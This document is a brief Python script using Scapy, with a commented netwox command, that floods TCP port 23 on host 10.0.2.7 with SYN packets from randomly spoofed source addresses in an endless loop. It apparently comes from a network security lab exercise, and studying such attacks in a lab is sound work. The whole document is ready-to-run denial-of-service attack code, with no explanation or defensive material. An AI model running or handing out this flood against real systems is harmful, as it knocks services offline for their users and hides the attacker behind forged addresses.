# Using netwox tool
# sudo netwox 76 -i 10.0.2.7 -p 23

#!/usr/bin/python3
from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

a = IP(dst="10.0.2.7")
b = TCP(sport=1551, dport=23, seq=1551, flags="S")  # S=SYN
pkt = a / b

while True:
    pkt["IP"].src = str(IPv4Address(getrandbits(32)))  # Random number as source IP
    send(pkt, verbose=0)
